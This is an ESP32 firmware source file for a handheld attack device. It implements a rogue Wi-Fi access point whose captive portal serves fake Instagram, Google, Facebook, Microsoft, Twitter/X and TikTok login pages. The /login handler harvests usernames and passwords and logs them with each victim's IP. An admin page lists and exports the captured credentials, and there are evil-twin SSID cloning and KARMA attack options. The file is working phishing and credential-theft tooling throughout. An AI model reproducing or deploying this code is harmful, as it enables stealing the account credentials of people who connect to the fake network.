#include "rogue_ap.h"
#include "config.h"
#include "utils.h"
#include "icons.h"
#include "credentials.h"
#include "phishing_pages.h"
#include "menu.h"
#include "pins.h"
#include <U8g2lib.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <WiFi.h>

// =================================================
// EXTERNAL REFERENCES
// =================================================
extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;
extern WebServer webServer;
extern DNSServer dnsServer;
extern CapturedCredential capturedCreds[];
extern int credCount;
extern String loginPages[7];

// =================================================
// GLOBAL VARIABLES
// =================================================
RogueAPConfig currentConfig;
bool rogueAPActive = false;
int rogueMenu = 0;
String selectedSSID = "";
bool inScanMenu = false;
int scanMenuOffset = 0;

// =================================================
// PAGE SELECTION MENU STATE
// =================================================
bool inPageSelectMenu = false;
int pageSelectIndex = 0;

const char* pageNames[] = {
    "📸 Instagram",
    "🔍 Google",
    "👤 Facebook",
    "💻 Microsoft",
    "🐦 Twitter/X",
    "🎵 TikTok",
    "🔧 Custom"
};

// =================================================
// ADMIN PAGE
// =================================================
String getRogueAdminPage() {
    String page = R"rawliteral(
<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Phishing</title>
<style>
body{font-family:monospace;background:#000;color:#0f0;padding:20px}
table{width:100%;border-collapse:collapse;margin:10px 0}
th,td{border:1px solid #0f0;padding:6px;text-align:left}
th{background:#0f0;color:#000}
button{background:#0f0;color:#000;border:none;padding:8px 16px;margin:4px;cursor:pointer}
.danger{background:#f44;color:#fff}
</style>
</head><body>
<h1>🔑 CREDENTIALS</h1>
<div>Captured: )rawliteral";
    page += String(credCount);
    page += R"rawliteral( | Clients: )rawliteral";
    page += String(WiFi.softAPgetStationNum());
    page += R"rawliteral( | Template: )rawliteral";
    page += String(pageNames[currentConfig.templateType]);
    page += R"rawliteral(</div>)rawliteral";
    if(credCount > 0) {
        page += "<table><tr><th>#</th><th>User</th><th>Pass</th><th>Type</th><th>IP</th></tr>";
        for(int i = 0; i < credCount; i++) {
            page += "<tr><td>" + String(i+1) + "</td><td>" + capturedCreds[i].username + "</td><td>" + capturedCreds[i].password + "</td><td>" + capturedCreds[i].type + "</td><td>" + capturedCreds[i].ip + "</td></tr>";
        }
        page += "</table>";
    }
    page += R"rawliteral(
<div style="margin-top:15px;">
<button onclick="fetch('/clear').then(()=>location.reload())">Clear</button>
<button onclick="fetch('/stop').then(()=>location.reload())" class="danger">Stop</button>
<button onclick="fetch('/reboot')">Reboot</button>
<button onclick="fetch('/export')">Export CSV</button>
</div>
</body></html>
)rawliteral";
    return page;
}

// =================================================
// START ROGUE AP
// =================================================
void startRogueAP(RogueAPConfig config) {
    if(rogueAPActive) stopRogueAP();
    delay(500);
    
    currentConfig = config;
    if(loginPages[0].length() == 0) initPhishingPages();
    loadCredentials();
    
    WiFi.mode(WIFI_AP);
    WiFi.softAPdisconnect(true);
    delay(100);
    
    int channel = config.channel;
    if(channel < 1 || channel > 13) channel = 6;
    
    if(config.enableWPA2 && config.wpaPassword.length() >= 8) {
        WiFi.softAP(config.ssid.c_str(), config.wpaPassword.c_str(), channel, 0, 1);
    } else {
        WiFi.softAP(config.ssid.c_str(), NULL, channel, 0, 1);
    }
    delay(100);
    
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1), IPAddress(192, 168, 4, 1), IPAddress(255, 255, 255, 0));
    delay(100);
    
    dnsServer.start(DNS_PORT, "*", WiFi.softAPIP());
    webServer.stop();
    delay(100);
    
    webServer.on("/", []() {
        webServer.send(200, "text/html", loginPages[currentConfig.templateType]);
    });
    
    // =================================================
    // IMPROVED LOGIN HANDLER - Captures all field types
    // =================================================
    webServer.on("/login", HTTP_POST, []() {
        String username = "", password = "";
        String clientIP = webServer.client().remoteIP().toString();
        String types[] = {"Instagram", "Google", "Facebook", "Microsoft", "Twitter/X", "TikTok", "Custom"};
        
        // Check all possible username field names
        if (webServer.hasArg("username")) {
            username = webServer.arg("username");
        } else if (webServer.hasArg("user")) {
            username = webServer.arg("user");
        } else if (webServer.hasArg("email")) {
            username = webServer.arg("email");
        } else if (webServer.hasArg("login")) {
            username = webServer.arg("login");
        } else if (webServer.hasArg("userid")) {
            username = webServer.arg("userid");
        } else if (webServer.hasArg("phone")) {
            username = webServer.arg("phone");
        } else if (webServer.hasArg("mail")) {
            username = webServer.arg("mail");
        }
        
        // Check all possible password field names
        if (webServer.hasArg("password")) {
            password = webServer.arg("password");
        } else if (webServer.hasArg("pass")) {
            password = webServer.arg("pass");
        } else if (webServer.hasArg("pwd")) {
            password = webServer.arg("pwd");
        } else if (webServer.hasArg("pw")) {
            password = webServer.arg("pw");
        }
        
        // Debug logging
        Serial.println("\n📥 LOGIN ATTEMPT");
        Serial.printf("  Username: %s\n", username.c_str());
        Serial.printf("  Password: %s\n", password.c_str());
        Serial.printf("  IP: %s\n", clientIP.c_str());
        
        // Log all arguments received
        for (int i = 0; i < webServer.args(); i++) {
            Serial.printf("  Arg %d: %s = %s\n", i, webServer.argName(i).c_str(), webServer.arg(i).c_str());
        }
        
        if (username.length() > 0 && password.length() > 0) {
            addCredential(username, password, clientIP, types[currentConfig.templateType]);
            Serial.printf("✅ Credential saved! Total: %d\n", credCount);
            
            String success = R"rawliteral(
<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta http-equiv="refresh" content="2;url=/"></head>
<body style="font-family:sans-serif;text-align:center;padding:50px;background:#fafafa">
<h2 style="color:#1877f2;">✅ Login Successful!</h2>
<p>Redirecting...</p>
</body></html>
)rawliteral";
            webServer.send(200, "text/html", success);
        } else {
            Serial.println("❌ Missing fields - username or password empty");
            webServer.send(400, "text/plain", "Missing fields");
        }
    });
    
    webServer.on("/admin", []() {
        webServer.send(200, "text/html", getRogueAdminPage());
    });
    
    webServer.on("/clear", []() {
        clearCredentials();
        webServer.send(200, "text/plain", "Cleared");
    });
    
    webServer.on("/stop", []() {
        webServer.send(200, "text/plain", "Stopping...");
        stopRogueAP();
    });
    
    webServer.on("/reboot", []() {
        webServer.send(200, "text/plain", "Rebooting...");
        delay(500);
        ESP.restart();
    });
    
    webServer.on("/export", []() {
        exportCredentials();
        webServer.send(200, "text/plain", "Exported to Serial");
    });
    
    webServer.on("/scan", []() {
        webServer.send(200, "text/plain", "Scanning...");
        scanNetworks();
    });
    
    webServer.on("/generate_204", []() {
        webServer.sendHeader("Location", "/", true);
        webServer.send(302, "text/plain", "");
    });
    webServer.on("/hotspot-detect.html", []() {
        webServer.sendHeader("Location", "/", true);
        webServer.send(302, "text/plain", "");
    });
    webServer.on("/connecttest.txt", []() {
        webServer.sendHeader("Location", "/", true);
        webServer.send(302, "text/plain", "");
    });
    webServer.on("/ncsi.txt", []() {
        webServer.sendHeader("Location", "/", true);
        webServer.send(302, "text/plain", "");
    });
    webServer.on("/favicon.ico", []() {
        webServer.send(200, "text/plain", "");
    });
    
    webServer.onNotFound([]() {
        webServer.sendHeader("Location", "/", true);
        webServer.send(302, "text/plain", "");
    });
    
    webServer.begin();
    rogueAPActive = true;
    
    Serial.println("\n✅ ROGUE AP RUNNING!");
    Serial.printf("📡 SSID: %s\n", config.ssid.c_str());
    Serial.printf("📡 Channel: %d\n", channel);
    if(config.enableWPA2) {
        Serial.printf("🔐 WPA2 Password: %s\n", config.wpaPassword.c_str());
    }
    Serial.printf("🌐 IP: %s\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("📱 Admin: http://%s/admin\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("📊 Page: %s\n", pageNames[currentConfig.templateType]);
}

// =================================================
// STOP ROGUE AP
// =================================================
void stopRogueAP() {
    if(rogueAPActive) {
        webServer.stop();
        dnsServer.stop();
        WiFi.softAPdisconnect(true);
        WiFi.mode(WIFI_OFF);
        rogueAPActive = false;
        Serial.println("⏹️ Rogue AP stopped");
    }
}

// =================================================
// SCAN NETWORKS
// =================================================
void scanNetworks() {
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);
    int n = WiFi.scanNetworks();
    if(n > 0) {
        Serial.printf("📡 Scanned %d networks\n", n);
        for(int i = 0; i < n && i < 10; i++) {
            String ssid = WiFi.SSID(i);
            if(ssid.length() == 0) ssid = "<Hidden>";
            Serial.printf("  %d. %s (Ch%d, %ddBm)\n", i+1, ssid.c_str(), WiFi.channel(i), WiFi.RSSI(i));
        }
    } else {
        Serial.println("📡 No networks found");
    }
    WiFi.mode(WIFI_OFF);
}

// =================================================
// SELECT TARGET NETWORK
// =================================================
void selectTargetNetwork(String ssid) {
    selectedSSID = ssid;
    Serial.printf("🎯 Selected target: %s\n", ssid.c_str());
    
    String lowerSSID = ssid;
    lowerSSID.toLowerCase();
    if(lowerSSID.indexOf("instagram") != -1 || lowerSSID.indexOf("insta") != -1) {
        currentConfig.templateType = PHISH_INSTAGRAM;
    } else if(lowerSSID.indexOf("google") != -1) {
        currentConfig.templateType = PHISH_GOOGLE;
    } else if(lowerSSID.indexOf("facebook") != -1 || lowerSSID.indexOf("fb") != -1) {
        currentConfig.templateType = PHISH_FACEBOOK;
    } else if(lowerSSID.indexOf("microsoft") != -1 || lowerSSID.indexOf("ms") != -1) {
        currentConfig.templateType = PHISH_MICROSOFT;
    } else if(lowerSSID.indexOf("twitter") != -1 || lowerSSID.indexOf("x") != -1) {
        currentConfig.templateType = PHISH_TWITTER;
    } else if(lowerSSID.indexOf("tiktok") != -1) {
        currentConfig.templateType = PHISH_TIKTOK;
    } else {
        currentConfig.templateType = PHISH_CUSTOM;
    }
    currentConfig.ssid = ssid;
    currentConfig.channel = 6;
}

// =================================================
// CLONE TARGET NETWORK
// =================================================
void cloneTargetNetwork() {
    if(selectedSSID.length() > 0) {
        currentConfig.ssid = selectedSSID;
        currentConfig.channel = 6;
        currentConfig.useClonedMAC = true;
        Serial.printf("🔄 Cloned: %s on channel %d\n", 
                     selectedSSID.c_str(), currentConfig.channel);
    } else {
        Serial.println("❌ No target selected to clone");
    }
}

// =================================================
// EVIL TWIN
// =================================================
void enableEvilTwin(String targetSSID) {
    selectTargetNetwork(targetSSID);
    currentConfig.useEvilTwin = true;
    currentConfig.preserveOriginal = true;
    startRogueAP(currentConfig);
    Serial.printf("👹 Evil Twin running as: %s\n", targetSSID.c_str());
}

// =================================================
// KARMA ATTACK
// =================================================
void enableKarmaAttack() {
    currentConfig.enableKarma = true;
    currentConfig.enableProbeResponse = true;
    Serial.println("👻 KARMA attack enabled - responding to all probes");
}

// =================================================
// ROGUE AP SETUP
// =================================================
void rogueAPSetup() {
    if(loginPages[0].length() == 0) initPhishingPages();
    loadCredentials();
    rogueAPActive = false;
    
    currentConfig = RogueAPConfig();
    currentConfig.ssid = "Free_WiFi";
    currentConfig.templateType = PHISH_INSTAGRAM;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawXBMP(56, 5, 16, 16, icon_phishing);
    CenteredStr(15, "Rogue AP");
    char credStr[32];
    sprintf(credStr, "Saved: %d", credCount);
    CenteredStr(28, credStr);
    CenteredStr(42, "SELECT: Menu");
    CenteredStr(55, "UP/DN: Navigate");
    u8g2.sendBuffer();
    
    Serial.println("🔱 Rogue AP initialized");
}

// =================================================
// ROGUE AP LOOP
// =================================================
void rogueAPLoop() {
    const char* mainItems[] = {
        "📡 Scan Networks",
        "🎯 Select Target",
        "🔄 Clone Network",
        "👹 Evil Twin",
        "📄 Select Page",
        "🔑 Start AP",
        "⏹️ Stop AP",
        "👻 KARMA Attack",
        "📤 Export Creds",
        "🗑️ Clear Creds",
        "⬅️ Back"
    };
    int mainCount = 11;
    
    if(isButtonPressed(BTN_BACK)) {
        if(rogueAPActive) stopRogueAP();
        exitModule();
        return;
    }
    
    // =================================================
    // PAGE SELECTION MENU
    // =================================================
    if(inPageSelectMenu) {
        drawScrollingMenu(pageNames, 7, pageSelectIndex, 6, "Select Login Page", 1);
        
        if(isButtonPressed(BTN_UP)) {
            pageSelectIndex = (pageSelectIndex - 1 + 7) % 7;
        }
        if(isButtonPressed(BTN_DOWN)) {
            pageSelectIndex = (pageSelectIndex + 1) % 7;
        }
        if(isButtonPressed(BTN_SELECT)) {
            currentConfig.templateType = (PhishingTemplate)pageSelectIndex;
            Serial.printf("📄 Selected page: %s\n", pageNames[pageSelectIndex]);
            inPageSelectMenu = false;
            rogueMenu = 0;
            u8g2.clearBuffer();
            u8g2.setFont(u8g2_font_6x10_tr);
            u8g2.drawXBMP(56, 5, 16, 16, icon_phishing);
            CenteredStr(30, pageNames[pageSelectIndex]);
            CenteredStr(45, "Selected!");
            u8g2.sendBuffer();
            delay(800);
        }
        if(isButtonPressed(BTN_BACK)) {
            inPageSelectMenu = false;
            rogueMenu = 0;
        }
        return;
    }
    
    // =================================================
    // SCAN RESULTS MENU
    // =================================================
    if(inScanMenu) {
        int n = WiFi.scanComplete();
        if(n > 0) {
            int displayCount = min(5, n);
            String scanItems[8];
            
            for(int i = 0; i < displayCount && i < 8; i++) {
                int idx = scanMenuOffset + i;
                if(idx < n) {
                    String ssid = WiFi.SSID(idx);
                    if(ssid.length() == 0) ssid = "<Hidden>";
                    if(ssid.length() > 22) ssid = ssid.substring(0, 19) + "...";
                    String item = ssid + " " + String(WiFi.RSSI(idx)) + "dBm";
                    if(WiFi.encryptionType(idx) == WIFI_AUTH_OPEN) item += " 🔓";
                    scanItems[i] = item;
                }
            }
            
            scanItems[displayCount] = "--- Select to choose ---";
            scanItems[displayCount + 1] = "⬅️ Back to menu";
            int totalItems = displayCount + 2;
            
            const char* scanMenuPtrs[8];
            for(int i = 0; i < totalItems && i < 8; i++) {
                scanMenuPtrs[i] = scanItems[i].c_str();
            }
            
            drawScrollingMenu(scanMenuPtrs, totalItems, rogueMenu, 6, "Networks", 1);
            
            if(isButtonPressed(BTN_UP)) {
                if(rogueMenu > 0) rogueMenu--;
            }
            if(isButtonPressed(BTN_DOWN)) {
                if(rogueMenu < totalItems - 1) rogueMenu++;
            }
            
            if(isButtonPressed(BTN_SELECT)) {
                if(rogueMenu < displayCount && n > 0) {
                    int idx = scanMenuOffset + rogueMenu;
                    if(idx < n) {
                        String ssid = WiFi.SSID(idx);
                        if(ssid.length() == 0) ssid = "<Hidden>";
                        selectTargetNetwork(ssid);
                        inScanMenu = false;
                        rogueMenu = 0;
                        WiFi.scanDelete();
                    }
                } else if(rogueMenu == displayCount + 1) {
                    inScanMenu = false;
                    rogueMenu = 0;
                    WiFi.scanDelete();
                }
            }
        } else {
            inScanMenu = false;
            rogueMenu = 0;
        }
        return;
    }
    
    // =================================================
    // MAIN MENU
    // =================================================
    drawScrollingMenu(mainItems, mainCount, rogueMenu, 6, "Rogue AP", 1);
    
    if(isButtonPressed(BTN_UP)) {
        rogueMenu = (rogueMenu - 1 + mainCount) % mainCount;
    }
    if(isButtonPressed(BTN_DOWN)) {
        rogueMenu = (rogueMenu + 1) % mainCount;
    }
    
    if(isButtonPressed(BTN_SELECT)) {
        switch(rogueMenu) {
            case 0:
                scanNetworks(); 
                break;
            case 1:
                if(WiFi.scanComplete() <= 0) {
                    scanNetworks();
                }
                inScanMenu = true;
                rogueMenu = 0;
                scanMenuOffset = 0;
                break;
            case 2:
                cloneTargetNetwork(); 
                break;
            case 3:
                if(selectedSSID.length() > 0) {
                    enableEvilTwin(selectedSSID);
                } else {
                    Serial.println("❌ No target selected");
                }
                break;
            case 4:
                inPageSelectMenu = true;
                pageSelectIndex = currentConfig.templateType;
                rogueMenu = 0;
                break;
            case 5:
                if(currentConfig.ssid.length() > 0) {
                    startRogueAP(currentConfig);
                } else {
                    Serial.println("❌ No SSID configured");
                }
                break;
            case 6:
                stopRogueAP(); 
                break;
            case 7:
                enableKarmaAttack(); 
                break;
            case 8:
                exportCredentials(); 
                break;
            case 9:
                clearCredentials(); 
                break;
            case 10:
                exitModule(); 
                return;
        }
    }
    
    if(rogueAPActive) {
        dnsServer.processNextRequest();
        webServer.handleClient();
    }
    
    delay(10);
}